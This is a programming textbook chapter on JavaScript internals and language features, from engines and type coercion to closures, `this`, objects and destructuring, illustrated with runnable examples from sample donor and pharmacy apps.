# Chapter 14: JavaScript in Depth

JavaScript is the only programming language every web browser runs. Every React component, every Next.js page, every NestJS controller and every Socket.IO event in this book is JavaScript in the end, because TypeScript is compiled to JavaScript before it runs (Chapter 1, How a Computer Works). When a React screen shows stale data, when `this` is suddenly `undefined`, when two API calls finish in the wrong order, or when a page leaks memory until the tab crashes, the cause is almost always a JavaScript rule the developer did not know.

Chapter 4 (Programming Fundamentals) introduced the ideas JavaScript shares with Dart and Python: variables, functions, closures, Promises and the event loop. This chapter goes deep into JavaScript itself. You will learn how the engine runs your code, the exact rules for types and coercion, scope, `this` and prototypes, the modern standard library (arrays, iterators, `Map`, `Set`, `Intl`, regular expressions), asynchronous code at a professional level, and the browser platform: the DOM, events, `fetch`, storage and the rendering loop. We finish with the tools that turn your source files into what users download, and the differences between JavaScript in the browser and in Node.js.

Every example here is plain JavaScript, so you can paste it into a browser console or save it as a `.mjs` file and run it with `node`. Chapter 15 (TypeScript) then adds types on top of everything you learn here.

**What you will learn in this chapter**

- Where JavaScript came from, what ECMAScript is, and how new features are added each year
- How engines such as V8 run your code, and what a runtime adds
- The eight types, `typeof`, and the exact rules of type coercion, `==` and `===`
- `var`, `let` and `const`, hoisting, the temporal dead zone and the scope chain
- Closures in real use: counters, memoisation, `once`, debounce
- The rules that decide `this`, and how arrow functions change them
- Objects, destructuring, spread and rest, optional chaining and nullish coalescing
- Prototypes and the prototype chain, and classes as a cleaner syntax over them
- Array methods, including the non-mutating ES2023 methods, and grouping
- Iterators, generators, async iteration, `Map`, `Set`, `WeakMap` and symbols
- ES modules vs CommonJS
- Promises in depth, `async`/`await` patterns, and error handling
- The event loop with rendering, timers, debounce and throttle
- The DOM API, events (bubbling, capturing, delegation), `fetch` and `AbortController`
- Browser storage: `localStorage`, `sessionStorage`, IndexedDB and cookies
- JSON, dates, `Intl` and regular expressions
- Immutability, memory leaks and performance
- Bundlers and tooling: Vite, webpack, esbuild, SWC, Babel, Turbopack
- Node.js JavaScript vs browser JavaScript

> **Analogy:** Throughout this chapter, think of JavaScript as **a theatre production**. The **script** is your code. The **actor** who performs it is the **engine** (V8). The **theatre** (the stage, lights, sound system and doors) is the **runtime**: a browser or Node.js, which gives the actor things to work with, such as the DOM or the file system. The **stage manager** is the **event loop**, who decides which scene happens next. The actor can only perform one line at a time, and can never be interrupted in the middle of a line.

## 14.1 Where JavaScript came from

> **The problem it solved:** In 1995 web pages were static documents. Every interaction, even checking that a form field was filled in, needed a round trip to the server and a full page reload over a slow dial-up connection. Netscape, the leading browser company, wanted a simple scripting language that designers could write directly inside HTML. **Brendan Eich** created the first version in about ten days in May 1995. It was called Mocha, then LiveScript, and was renamed **JavaScript** at the end of 1995, mainly for marketing, because Sun's Java was fashionable. Apart from some syntax, the two languages are unrelated.

### ECMAScript: the standard

Microsoft quickly built its own copy, called JScript, for Internet Explorer. To stop the language splitting into incompatible versions, Netscape gave it to the standards body **Ecma International**, which published the first official specification, **ECMA-262**, in 1997. The language defined there is called **ECMAScript**. "JavaScript" is the name everybody uses for implementations of it.

| Version | Year | What it brought |
|---|---|---|
| ES1 | 1997 | The first standard |
| ES3 | 1999 | Regular expressions, `try`/`catch`; the version the web used for ten years |
| ES4 | abandoned | A huge redesign that the committee could not agree on |
| ES5 | 2009 | Strict mode, `JSON`, `Array.prototype.map/filter/reduce/forEach` |
| **ES2015 (ES6)** | 2015 | The big modernisation: `let`/`const`, arrow functions, classes, modules, Promises, template literals, destructuring, `Map`/`Set`, symbols, iterators, generators |
| ES2017 | 2017 | `async`/`await` |
| ES2020 | 2020 | Optional chaining `?.`, nullish coalescing `??`, `BigInt`, `Promise.allSettled`, `globalThis`, dynamic `import()` |
| ES2022 | 2022 | Class fields and `#private`, top-level `await`, `.at()`, `Object.hasOwn`, error `cause` |
| ES2023 | 2023 | `toSorted`, `toReversed`, `toSpliced`, `with`, `findLast` |
| ES2024 | 2024 | `Object.groupBy`, `Map.groupBy`, `Promise.withResolvers` |
| ES2025 | 2025 | Iterator helpers, new `Set` methods (`union`, `intersection`...), `Promise.try`, `RegExp.escape` |

Since 2015 a new edition is published **every year**, named after the year. The committee that designs the language is **TC39**. Every new feature goes through numbered **stages**, from an idea (stage 0) to finished (stage 4). Only stage 4 features go into the yearly edition. Browsers often ship features at stage 3, before they are officially finished.

> **Difference:** **JavaScript vs ECMAScript.** ECMAScript is the **specification**: a document that defines the language's syntax and built-in objects such as `Array` and `Promise`. JavaScript is the language as **implemented** by engines, plus the APIs that browsers and Node.js add. `Array.prototype.map` is ECMAScript. `document.querySelector`, `fetch` and `fs.readFile` are **not**; they come from the runtime.

> **Tip:** When you need to know whether a feature works in your users' browsers, check MDN (developer.mozilla.org) or caniuse.com. For Node.js, check the Node release notes or node.green. Never assume a feature from a blog post exists in your target environment.

> **In one line:** JavaScript is the popular name for ECMAScript, a standard that TC39 extends every year, plus whatever extra APIs the browser or Node.js provides.

> **From the past:** The "abandoned" ES4 in the table above was one of the biggest standards fights on the web. Through the mid-2000s, Mozilla, Adobe and others worked on ES4, which added classes, optional static types, packages and much more. Microsoft and Yahoo argued it was too large and would break the existing web, and the committee split. In 2008 TC39 dropped ES4, agreed on a smaller update that became **ES5** in 2009, and planned the remaining ideas as a long-term project called **Harmony**, which eventually shipped as ES2015. The lesson for you: the web cannot break old sites, so new language features arrive in small, compatible steps, and that rule explains many of JavaScript's odd corners.

## 14.2 Engines and runtimes

### What the engine does

A **JavaScript engine** is the program that reads and executes JavaScript.

| Engine | Used by |
|---|---|
| **V8** (Google) | Chrome, Edge, Node.js, Deno |
| **SpiderMonkey** (Mozilla) | Firefox |
| **JavaScriptCore** (Apple) | Safari, Bun |

```text
  your-file.js
       │
       ▼
  Parser ──────────────► AST (a tree that represents your code)
       │
       ▼
  Interpreter (V8: Ignition) ──► bytecode, starts running at once
       │
       │  the engine watches which functions run often ("hot")
       ▼
  Optimising compiler (V8: TurboFan and others)
       │  compiles hot functions to fast machine code,
       │  assuming the types it has seen so far
       ▼
  Machine code ── if an assumption breaks (a number becomes
                  a string), "deoptimise" back to bytecode
```

This is the JIT compilation from Chapter 1. Two internal ideas explain most JavaScript performance advice:

- **Hidden classes (shapes).** The engine groups objects that have the same properties added in the same order, so it can find `donor.city` at a fixed position instead of searching. Creating all your objects with the same shape (for example, always through one function or class) keeps code fast.
- **Inline caches.** When a line such as `d.city` always sees objects of the same shape, the engine remembers where `city` lives and skips the lookup next time.

```javascript
// Same shape: fast, predictable
function makeDonor(name, city) {
  return { name, city, available: true };   // always the same keys, same order
}

// Shapes change: harder to optimise
const d = {};
d.name = "Ayesha";
if (Math.random() > 0.5) d.city = "Lahore";   // some objects get city, some do not
d.available = true;
```

> **Note:** You rarely need to think about hidden classes in application code. They matter in hot loops processing thousands of objects, such as parsing GPS points in NOX. Clarity first, then measure (section 14.31).

### What the runtime adds

The engine alone knows only the ECMAScript language. It cannot draw on screen, make a network request or read a file. The **runtime** wraps the engine and adds those abilities, plus the event loop.

```text
          Browser runtime                       Node.js runtime
  ┌──────────────────────────────┐   ┌──────────────────────────────┐
  │  V8 / SpiderMonkey / JSC     │   │  V8                          │
  │  (the ECMAScript language)   │   │  (the ECMAScript language)   │
  ├──────────────────────────────┤   ├──────────────────────────────┤
  │  Web APIs:                   │   │  Node APIs:                  │
  │  DOM (document), events,     │   │  fs, path, http, crypto,     │
  │  fetch, localStorage,        │   │  process, Buffer, streams,   │
  │  IndexedDB, Canvas, workers  │   │  child_process, workers      │
  ├──────────────────────────────┤   ├──────────────────────────────┤
  │  Event loop + rendering      │   │  Event loop (libuv)          │
  └──────────────────────────────┘   └──────────────────────────────┘
  Shared by both: fetch, URL, AbortController, setTimeout,
  structuredClone, TextEncoder, crypto.randomUUID, console
```

> **Difference:** **engine vs runtime.** The engine (V8) parses and executes JavaScript and manages memory. The runtime (Chrome, Node.js, Deno, Bun) embeds an engine and adds APIs and an event loop. The same `Array.map` works everywhere because it is part of the engine; `document` works only in browsers and `fs` only in server runtimes because they come from the runtime.

### Running JavaScript

```bash
node                          # REPL: type expressions, see results; Ctrl+D to exit
node script.mjs               # run a file as an ES module (.mjs)
node --watch script.mjs       # re-run on every save
node -e "console.log(2 ** 10)"   # run one line
```

```html
<!-- In a web page: type="module" enables import/export and strict mode -->
<script type="module" src="/app.js"></script>
```

> **Try it:** Open any web page, press F12 (or Ctrl+Shift+J) to open the browser console, and type `typeof document`. You get `"object"`. Now run `node -e "console.log(typeof document)"` in a terminal. You get `"undefined"`. Same language, different runtime.

> **In one line:** The engine runs the language; the runtime (browser or Node.js) gives it a world to talk to and an event loop to schedule work.

> **From the past:** In September 2008 Google released the **Chrome** browser together with a new JavaScript engine, **V8**. Most engines of the time interpreted JavaScript slowly, but V8 compiled it to machine code, and Google showed it running benchmarks many times faster than its rivals. Mozilla, Apple and Microsoft answered with their own compiling engines, and a speed race followed for several years. Fast JavaScript made web apps such as Google Docs practical, and in 2009 Ryan Dahl built Node.js on top of V8. The lesson for you: a faster engine changed what people were willing to build in the language, which is why it pays to know how the engine optimises your code.

## 14.3 Values and types

JavaScript has **eight** types. Seven are **primitives**: simple values that cannot be changed. The eighth is **object**, which covers everything else, including arrays, functions, dates and maps.

| Type | Examples | `typeof` result |
|---|---|---|
| `undefined` | `undefined` | `"undefined"` |
| `null` | `null` | `"object"` (a historic bug, kept for compatibility) |
| `boolean` | `true`, `false` | `"boolean"` |
| `number` | `42`, `3.14`, `-0`, `NaN`, `Infinity` | `"number"` |
| `bigint` | `9007199254740993n` | `"bigint"` |
| `string` | `"O+"`, `'Lahore'`, `` `Hi ${name}` `` | `"string"` |
| `symbol` | `Symbol("id")` | `"symbol"` |
| `object` | `{}`, `[]`, `new Date()`, `new Map()` | `"object"` |
| (function, a kind of object) | `function () {}`, `() => {}` | `"function"` |

```javascript
console.log(typeof null);          // "object"  ← the bug; check with value === null
console.log(typeof []);            // "object"  ← use Array.isArray([]) instead
console.log(typeof NaN);           // "number"  ← "Not a Number" is a number
console.log(typeof (() => {}));    // "function"
```

> **Difference:** **`undefined` vs `null`.** `undefined` means "no value was ever given": a variable declared but not assigned, a missing object property, a missing function argument, a function with no `return`. `null` means "intentionally empty", set on purpose by a programmer. JSON has `null` but no `undefined`, so APIs send `null`. A common convention: never assign `undefined` yourself; use `null` when you mean "empty".

### Primitives are immutable and copied by value

```javascript
let city = "Lahore";
const upper = city.toUpperCase();   // creates a NEW string
console.log(city);                  // "Lahore": the original never changes

let a = 5;
let b = a;          // copies the value 5
b = 10;
console.log(a);     // 5
```

Primitives have no methods of their own. When you write `"abc".toUpperCase()`, the engine briefly wraps the string in a `String` object to find the method, then discards the wrapper. Never create wrappers yourself with `new String("abc")`; they behave like objects in comparisons.

### Numbers in detail

All ordinary numbers are 64-bit floating-point values (Chapter 1). That gives you some special values to know:

```javascript
console.log(0.1 + 0.2);                 // 0.30000000000000004
console.log(Number.MAX_SAFE_INTEGER);   // 9007199254740991 (2^53 - 1)
console.log(2 ** 53 + 1);               // 9007199254740992 ← wrong, precision lost
console.log(1 / 0, -1 / 0);             // Infinity -Infinity
console.log(Number("4px"));             // NaN
console.log(NaN === NaN);               // false ← NaN is not equal to anything, even itself
console.log(Number.isNaN(NaN));         // true  ← the correct check
console.log(Number.isInteger(5.0));     // true
console.log((1234.5678).toFixed(2));    // "1234.57" (a string, for display)
console.log(1_000_000);                 // 1000000: underscores make big numbers readable
```

> **Common mistake:** Using the global `isNaN("hello")`, which converts its argument to a number first and returns `true` for any non-numeric string. `Number.isNaN` returns `true` only for the actual `NaN` value. Likewise prefer `Number.parseFloat` and `Number.isFinite` to the old global versions.

### Strings in detail

```javascript
const name = "Ayesha";
const msg = `Donor ${name} has blood group ${"O-"}`;   // template literal: interpolation
const multi = `Line one
Line two`;                                              // real line breaks are kept

console.log("Gujrat".includes("raj"));     // true
console.log("  O+ ".trim());               // "O+"
console.log("a,b,c".split(","));           // ["a", "b", "c"]
console.log("5".padStart(3, "0"));         // "005"
console.log("Lahore".at(-1));              // "e" (negative index counts from the end)
```

Strings are stored as UTF-16, so `.length` counts UTF-16 units, not visible characters (Chapter 1). To count what a user sees, use `Intl.Segmenter` (section 14.27):

```javascript
const family = "👨‍👩‍👧";
console.log(family.length);                     // 8
const seg = new Intl.Segmenter("en", { granularity: "grapheme" });
console.log([...seg.segment(family)].length);   // 1 visible character
```

> **In one line:** JavaScript has seven immutable primitive types plus objects, `typeof` has two famous quirks (`null` and arrays), and `NaN` must be checked with `Number.isNaN`.

## 14.4 Type coercion, `==` and `===`

**Coercion** means JavaScript converting a value from one type to another automatically. It is the source of the language's most famous surprises. Once you know the three conversions it uses, the surprises become predictable.

### The three conversions

**1. To boolean.** Used by `if`, `&&`, `||`, `!` and the ternary operator. Only eight values are **falsy**. Everything else, including `"0"`, `"false"`, `[]` and `{}`, is **truthy**.

```javascript
// The complete list of falsy values
false, 0, -0, 0n, "", null, undefined, NaN
```

**2. To number.** Used by maths operators other than `+` (`-`, `*`, `/`, `%`), by comparisons such as `<`, and by unary `+`.

| Value | `Number(value)` |
|---|---|
| `""` and `" "` | `0` |
| `" 42 "` | `42` (spaces are trimmed) |
| `"4px"` | `NaN` |
| `true` / `false` | `1` / `0` |
| `null` | `0` |
| `undefined` | `NaN` |
| `[]` | `0` (becomes `""`, then `0`) |
| `[7]` | `7` |
| `{}` | `NaN` |

**3. To string.** Used by `+` when **either** side is a string, and by template literals.

```javascript
console.log(1 + "2");          // "12"  ← + with a string means concatenation
console.log("3" * "4");        // 12    ← * always means maths
console.log("5" - 2);          // 3
console.log(true + 1);         // 2
console.log(null + 1);         // 1
console.log(undefined + 1);    // NaN
console.log([] + []);          // ""    ← both arrays become ""
console.log([] + {});          // "[object Object]"
console.log(+"");              // 0
```

Objects are converted to primitives first, by calling their `valueOf()` and `toString()` methods (or a `Symbol.toPrimitive` method, section 14.16). That is why `[]` becomes `""` and `{}` becomes `"[object Object]"`.

> **Real-world example:** An HTML form field always gives you a **string**. In the Pillpoint cart, `quantityInput.value + 1` with a value of `"2"` produces `"21"`, not `3`, and the user is quietly charged for 21 boxes of medicine. Convert input explicitly with `Number(input.value)` or `input.valueAsNumber`, validate it (`Number.isInteger(n) && n > 0`), and only then do maths. Validate again on the NestJS server, because the browser can be bypassed.

### `==` vs `===`

`===` (**strict equality**) compares without coercion: different types are never equal. `==` (**loose equality**) converts types first, following a set of rules that few people remember.

```javascript
console.log(0 == "");              // true
console.log(0 == "0");             // true
console.log("" == "0");            // false  ← so == is not even transitive
console.log(null == undefined);    // true
console.log(null == 0);            // false
console.log([1] == 1);             // true
console.log(NaN == NaN);           // false

console.log(0 === "");             // false
console.log(null === undefined);   // false
```

> **Difference:** **`==` vs `===` vs `Object.is`.** `===` checks type and value with no conversion and is what you should use almost everywhere. `==` converts types first, which leads to results like `0 == ""` being `true`. `Object.is(a, b)` is like `===` but treats `NaN` as equal to `NaN` and `0` as different from `-0`; React uses it to decide whether state has changed.

There is one widely accepted use of `==`: `value == null` is `true` for both `null` and `undefined`, and nothing else. Many style guides allow exactly this one case.

```javascript
function display(name) {
  if (name == null) return "Anonymous donor";   // catches null and undefined only
  return name;
}
```

### Equality of objects

Objects (including arrays) are compared by **reference**, never by content (Chapter 1).

```javascript
console.log({ a: 1 } === { a: 1 });   // false: two different objects
console.log([1, 2] === [1, 2]);       // false
const x = { a: 1 };
const y = x;
console.log(x === y);                 // true: the same object
```

To compare content, compare the fields you care about, or use a deep-equality helper from a library (for example, `isDeepStrictEqual` from `node:util` in Node).

> **Remember:** Use `===` and `!==` by default. Convert types yourself with `Number()`, `String()` and `Boolean()` so the code says what it means. ESLint's `eqeqeq` rule can enforce this.

> **In one line:** Coercion converts values to boolean, number or string by fixed rules; `===` avoids it entirely, and objects are equal only when they are the same reference.

## 14.5 `var`, `let`, `const`, hoisting and the temporal dead zone

| | `var` | `let` | `const` |
|---|---|---|---|
| Scope | Function | Block `{ }` | Block `{ }` |
| Can be reassigned | Yes | Yes | No |
| Can be redeclared in the same scope | Yes | No | No |
| Hoisted | Yes, initialised to `undefined` | Yes, but in the TDZ until declared | Yes, but in the TDZ until declared |
| Creates a property on the global object (scripts) | Yes | No | No |

### Hoisting

Before running a scope, the engine scans it and registers every declaration. This is called **hoisting**: declarations behave as if they had moved to the top.

```javascript
console.log(typeof hoisted);   // "undefined": the var exists but has no value yet
console.log(greet());          // "hello": function declarations are fully hoisted
var hoisted = 1;
function greet() { return "hello"; }
```

### The temporal dead zone (TDZ)

`let` and `const` are hoisted too, but they cannot be touched until the line that declares them runs. The period between the start of the scope and the declaration is the **temporal dead zone**.

```javascript
{
  // TDZ for `limit` starts here
  console.log(limit);      // ReferenceError: Cannot access 'limit' before initialization
  const limit = 10;        // TDZ ends here
}
```

The TDZ is a feature: reading a variable before it has its value is almost always a bug, and `let`/`const` turn that bug into an immediate, clear error instead of a silent `undefined`.

### The classic loop bug

```javascript
const fns = [];
for (var i = 0; i < 3; i++) fns.push(() => i);
console.log(fns.map((f) => f()));   // [3, 3, 3]

const fns2 = [];
for (let j = 0; j < 3; j++) fns2.push(() => j);
console.log(fns2.map((f) => f()));  // [0, 1, 2]
```

With `var`, there is one `i` for the whole function, and every arrow function closes over that same variable, which is `3` when they finally run. With `let`, each loop iteration gets a **new** binding, so each function remembers its own value.

> **Common mistake:** Thinking `const` makes a value unchangeable. `const` only stops the **variable** from being reassigned. The object it points to can still change: `const donor = { city: "Lahore" }; donor.city = "Gujrat";` works fine. To stop changes to the object itself, use `Object.freeze(donor)` (shallow), or design your code to create new objects instead (section 14.29).

> **Difference:** **`let` vs `const`.** Both are block-scoped and have a TDZ. `const` cannot be reassigned, which tells the reader "this name will always refer to this value". Use `const` by default and `let` only when you really reassign (a counter, an accumulator). Do not use `var` in new code.

> **In one line:** All declarations are hoisted, but `let` and `const` stay in a temporal dead zone until their line runs, are block-scoped, and should replace `var` everywhere.

## 14.6 The scope chain and closures in depth

### Lexical scope and the scope chain

**Scope** is the region of code where a name is visible. JavaScript uses **lexical scope**: what a function can see is decided by **where it is written** in the source, not by where it is called from.

Each function call and each block creates an **environment** that holds its variables and a link to the environment it was written inside. Looking up a name walks along these links, outward, until the name is found or the global scope is reached. That chain of links is the **scope chain**.

```javascript
const country = "Pakistan";            // global scope

function outer() {
  const city = "Gujrat";               // outer's scope

  function inner() {
    const area = "Civil Lines";        // inner's scope
    console.log(area, city, country);  // found in: inner → outer → global
  }
  inner();
}
outer();
```

```text
 inner's environment     { area }
        │ outer link
        ▼
 outer's environment     { city, inner }
        │ outer link
        ▼
 global environment      { country, outer }
        │ outer link
        ▼
       null              → ReferenceError: x is not defined
```

### Closures

A **closure** is a function together with the environment it was created in. Because functions keep the link to their birth environment, they can still read and change those variables after the outer function has returned. Chapter 4 introduced closures; here are the patterns you will use in real code.

```javascript
// 1. Private state: nothing outside can touch `count`
function createCounter() {
  let count = 0;
  return {
    increment: () => ++count,
    current: () => count,
  };
}
const alerts = createCounter();
alerts.increment();
alerts.increment();
console.log(alerts.current());   // 2
```

```javascript
// 2. Memoisation: remember results of an expensive pure function
function memoize(fn) {
  const cache = new Map();             // lives in the closure, one per memoised function
  return (arg) => {
    if (cache.has(arg)) return cache.get(arg);
    const result = fn(arg);
    cache.set(arg, result);
    return result;
  };
}

const slowSquare = (n) => { for (let i = 0; i < 1e7; i++); return n * n; };
const fastSquare = memoize(slowSquare);
fastSquare(9);   // slow the first time
fastSquare(9);   // instant: read from the cache
```

```javascript
// 3. once: run a function at most one time (e.g. initialise a socket)
function once(fn) {
  let called = false;
  let result;
  return (...args) => {
    if (!called) {
      called = true;
      result = fn(...args);
    }
    return result;
  };
}

const connect = once(() => { console.log("connecting..."); return { id: 1 }; });
connect();   // logs "connecting..."
connect();   // returns the same object, logs nothing
```

Debounce and throttle, two more closure patterns, appear in section 14.21.

> **Warning:** A closure keeps its whole environment alive as long as the function exists. A closure stored in a long-lived place (a global cache, an event listener that is never removed, a `setInterval`) can keep large objects in memory forever. This is one of the most common causes of memory leaks in browser apps and Node servers (section 14.30).

> **Real-world example:** React hooks are closures. Each render of a component creates new functions that close over that render's `state`. If a `setInterval` callback created on the first render reads `count`, it keeps reading the first render's value forever. This "stale closure" bug is why React tells you to use the updater form `setCount((c) => c + 1)` or to list dependencies in `useEffect` (Chapter 16, React).

> **In one line:** Names are looked up through the scope chain decided by where code is written, and a closure is a function that keeps that chain alive after its outer function returns.

## 14.7 `this`: the four rules

`this` is a special keyword whose value is decided **when a normal function is called**, not when it is written. That is the opposite of scope, and it is why `this` confuses so many developers. There are four rules, checked in this order.

| Rule | How the function is called | `this` is |
|---|---|---|
| 1. `new` binding | `new Donor()` | the brand-new object |
| 2. Explicit binding | `fn.call(obj)`, `fn.apply(obj)`, `fn.bind(obj)()` | `obj` |
| 3. Implicit binding | `obj.fn()` | `obj` (the object before the dot) |
| 4. Default binding | `fn()` | `undefined` in strict mode (modules, classes); the global object in old sloppy scripts |

```javascript
"use strict";   // modules and classes are always strict

const donor = {
  name: "Ayesha",
  greet() {
    return `Hi, I am ${this.name}`;
  },
};

console.log(donor.greet());              // rule 3: "Hi, I am Ayesha"

const greet = donor.greet;               // copy the function out of the object
// greet();                              // rule 4: this is undefined → TypeError

console.log(greet.call({ name: "Bilal" }));    // rule 2: "Hi, I am Bilal"
const bound = greet.bind({ name: "Sana" });    // bind returns a new function
console.log(bound());                          // "Hi, I am Sana"
```

> **Common mistake:** Passing a method as a callback, such as `setTimeout(donor.greet, 100)` or `button.addEventListener("click", tracker.onClick)`. The function is passed **without** its object, so when it is called later, rule 4 applies and `this` is `undefined` (or, in DOM event listeners, the element that fired the event). Fix it with an arrow wrapper `() => donor.greet()`, with `donor.greet.bind(donor)`, or by defining the method as an arrow-function class field (below).

### Arrow functions have no `this` of their own

An arrow function does not follow any of the four rules. It takes `this` from the scope where it was **written**, like any other variable. `call`, `apply` and `bind` cannot change it.

```javascript
class LocationTracker {
  points = [];

  // Normal method: `this` depends on how it is called
  addMethod(p) { this.points.push(p); }

  // Arrow function stored in a class field: `this` is always the instance
  addArrow = (p) => { this.points.push(p); };
}

const t = new LocationTracker();
const m = t.addMethod;
const a = t.addArrow;
// m({ lat: 1 });          // TypeError: Cannot read properties of undefined
a({ lat: 1 });             // works: arrow captured `this` when the instance was created
console.log(t.points.length);   // 1
```

> **Difference:** **normal function vs arrow function.** A normal function gets its `this` from **how it is called**, has its own `arguments` object, and can be used with `new`. An arrow function takes `this` from **where it is written**, has no `arguments`, cannot be used with `new`, and has no `prototype`. Use arrows for callbacks and short functions; use normal methods (or method shorthand) on objects and classes when you want `this` to be the object.

> **Difference:** **`call` vs `apply` vs `bind`.** All three set `this` explicitly. `call(obj, a, b)` calls the function now with arguments listed one by one. `apply(obj, [a, b])` calls it now with arguments in an array. `bind(obj, a)` does not call it; it returns a **new** function with `this` (and optionally the first arguments) fixed forever.

### `this` at the top level, and `globalThis`

At the top level of an ES module, `this` is `undefined`. At the top of a classic script it is the global object. To reach the global object anywhere, use `globalThis`, which is `window` in browsers and `global` in Node.

> **In one line:** For normal functions, `this` is set by the call (`new`, explicit, `obj.`, or nothing), while arrow functions simply borrow `this` from where they were written.

## 14.8 Functions in depth

```javascript
// Function declaration: hoisted, has its own this
function distanceKm(a, b) { /* ... */ }

// Function expression: not hoisted (the variable is)
const area = function (r) { return Math.PI * r * r; };

// Arrow function: concise, lexical this
const double = (n) => n * 2;
const makePoint = (lat, lng) => ({ lat, lng });   // wrap an object literal in ( )

// Default parameters (evaluated at call time, can use earlier parameters)
function search(query, radiusKm = 10, limit = radiusKm * 2) {
  return { query, radiusKm, limit };
}
console.log(search("O-"));            // { query: "O-", radiusKm: 10, limit: 20 }

// Rest parameters collect the remaining arguments into a real array
function logAll(level, ...messages) {
  console.log(`[${level}]`, messages.join(" "));
}
logAll("info", "server", "started", "on", 3000);
```

### Functions are objects

Functions are first-class values: you can store them in variables, pass them as arguments, return them, and even give them properties. A function that takes or returns another function is a **higher-order function** (Chapter 4).

```javascript
function withTiming(fn) {
  return (...args) => {
    const start = performance.now();
    const result = fn(...args);
    console.log(`${fn.name} took ${(performance.now() - start).toFixed(1)} ms`);
    return result;
  };
}

const timedSort = withTiming(function sortDonors(list) {
  return list.toSorted((a, b) => a.distanceKm - b.distanceKm);
});
timedSort([{ distanceKm: 3 }, { distanceKm: 1 }]);
```

### Immediately invoked function expressions (IIFE)

Before modules existed, the only way to make private variables in a script was to wrap code in a function and call it immediately. You will still see this in older code and in some bundler output.

```javascript
(function () {
  const secret = "only visible in here";
  console.log(secret);
})();
```

> **Note:** Modern code rarely needs IIFEs: every ES module already has its own scope (section 14.17). One modern use remains: running `async` code at the top level of a CommonJS file, `(async () => { await main(); })();`.

> **In one line:** Functions are values with parameters that can have defaults and rest arguments, and higher-order functions build behaviour by wrapping other functions.

## 14.9 Objects in depth

### Creating and reading objects

```javascript
const field = "bloodGroup";
const city = "Gujrat";

const donor = {
  name: "Ayesha",
  city,                           // shorthand for city: city
  [field]: "O-",                  // computed key: the key is the value of `field`
  "last-donation": "2026-08-01",  // keys that are not valid names need quotes
  describe() {                    // method shorthand
    return `${this.name} (${this[field]})`;
  },
};

console.log(donor.name);                 // dot access
console.log(donor["last-donation"]);     // bracket access for any key or a variable
console.log("city" in donor);            // true: key exists (also checks the prototype chain)
console.log(Object.hasOwn(donor, "city"));  // true: own key only
delete donor.city;                       // remove a property
```

### Looping over objects

```javascript
const stock = { panadol: 12, brufen: 0, augmentin: 4 };

console.log(Object.keys(stock));      // ["panadol", "brufen", "augmentin"]
console.log(Object.values(stock));    // [12, 0, 4]
for (const [medicine, qty] of Object.entries(stock)) {
  console.log(`${medicine}: ${qty}`);
}

// entries → transform → back to an object
const inStock = Object.fromEntries(
  Object.entries(stock).filter(([, qty]) => qty > 0),
);
console.log(inStock);                 // { panadol: 12, augmentin: 4 }
```

### Getters and setters

```javascript
const reading = {
  celsius: 37,
  get fahrenheit() { return this.celsius * 9 / 5 + 32; },     // computed on read
  set fahrenheit(f) { this.celsius = (f - 32) * 5 / 9; },     // runs on assignment
};
console.log(reading.fahrenheit);   // 98.6
reading.fahrenheit = 212;
console.log(reading.celsius);      // 100
```

### Copying and freezing

```javascript
const original = { name: "Ali", address: { city: "Lahore" } };

const shallow = { ...original };              // new outer object, shared inner objects
const deep = structuredClone(original);       // copies every level (also Map, Set, Date)

shallow.address.city = "Gujrat";
console.log(original.address.city);           // "Gujrat" ← shared!
console.log(deep.address.city);               // "Lahore"

const config = Object.freeze({ port: 3000 });
// config.port = 4000;   // TypeError in strict mode (modules); silently ignored in old scripts
console.log(Object.isFrozen(config));         // true
```

> **Common mistake:** Copying an object with `JSON.parse(JSON.stringify(obj))`. It silently turns `Date` objects into strings, drops `undefined` values and functions, turns `NaN` into `null`, loses `Map` and `Set`, and throws on `BigInt` (section 14.26). Use `structuredClone` for deep copies.

### Optional chaining, nullish coalescing and logical assignment

```javascript
const res = { data: { donor: null } };

console.log(res.data?.donor?.name);      // undefined, instead of a TypeError
console.log(res.data?.donor?.["city"]);  // works with brackets
console.log(res.onUpdate?.());           // calls only if the function exists

const radius = 0;
console.log(radius || 10);               // 10 ← wrong: 0 is falsy
console.log(radius ?? 10);               // 0  ← right: only null/undefined trigger the default

const options = {};
options.retries ??= 3;                   // assign only if null or undefined
options.verbose ||= false;               // assign if falsy
options.count &&= options.count + 1;     // assign only if truthy
```

> **Difference:** **`||` vs `??`.** `a || b` returns `b` when `a` is **any falsy value**, including `0`, `""` and `false`. `a ?? b` returns `b` only when `a` is `null` or `undefined`. For defaults where `0`, an empty string or `false` are valid values (a radius of 0 km, an empty search, "notifications off"), use `??`.

> **Warning:** Optional chaining hides errors as well as preventing them. If `user?.profile?.email` is `undefined` because the API changed its response shape, your code keeps running with missing data. Use `?.` where a value is genuinely optional, and validate API responses at the boundary (for example, with Zod, Chapter 15) so wrong shapes fail loudly.

> **In one line:** Objects are flexible key-value records; use `Object.entries` to transform them, `structuredClone` to deep-copy them, `?.` for optional paths and `??` for defaults that respect `0` and `""`.

## 14.10 Destructuring, spread and rest

**Destructuring** unpacks values from arrays or properties from objects into variables. **Spread** (`...` on the right side) expands a collection into its elements. **Rest** (`...` on the left side or in parameters) gathers the remaining elements.

```javascript
// Object destructuring with renaming, defaults and nesting
const donor = { id: 7, name: "Ayesha", location: { lat: 32.57, lng: 74.08 } };
const {
  name,
  bloodGroup = "unknown",              // default if missing or undefined
  location: { lat, lng },              // nested
  id: donorId,                         // rename id → donorId
} = donor;
console.log(name, bloodGroup, lat, lng, donorId);

// Array destructuring: by position
const [first, , third = 0] = [10, 20];
console.log(first, third);             // 10 0

// Swap without a temporary variable
let a = 1, b = 2;
[a, b] = [b, a];

// Rest in destructuring: "everything else"
const { password, ...publicUser } = { id: 1, email: "a@b.pk", password: "secret" };
console.log(publicUser);               // { id: 1, email: "a@b.pk" }
```

```javascript
// Destructuring parameters: the standard way to accept options
function findDonors({ bloodGroup, radiusKm = 10, availableOnly = true } = {}) {
  return `${bloodGroup} within ${radiusKm} km, available only: ${availableOnly}`;
}
console.log(findDonors({ bloodGroup: "O-" }));
console.log(findDonors());             // the "= {}" default prevents a TypeError
```

```javascript
// Spread: copy and combine
const defaults = { radiusKm: 10, limit: 20 };
const query = { ...defaults, radiusKm: 5 };       // later keys win: { radiusKm: 5, limit: 20 }

const nearby = [1, 2];
const all = [...nearby, 3, ...[4, 5]];            // [1, 2, 3, 4, 5]
console.log(Math.max(...all));                    // 5: spread array into arguments
```

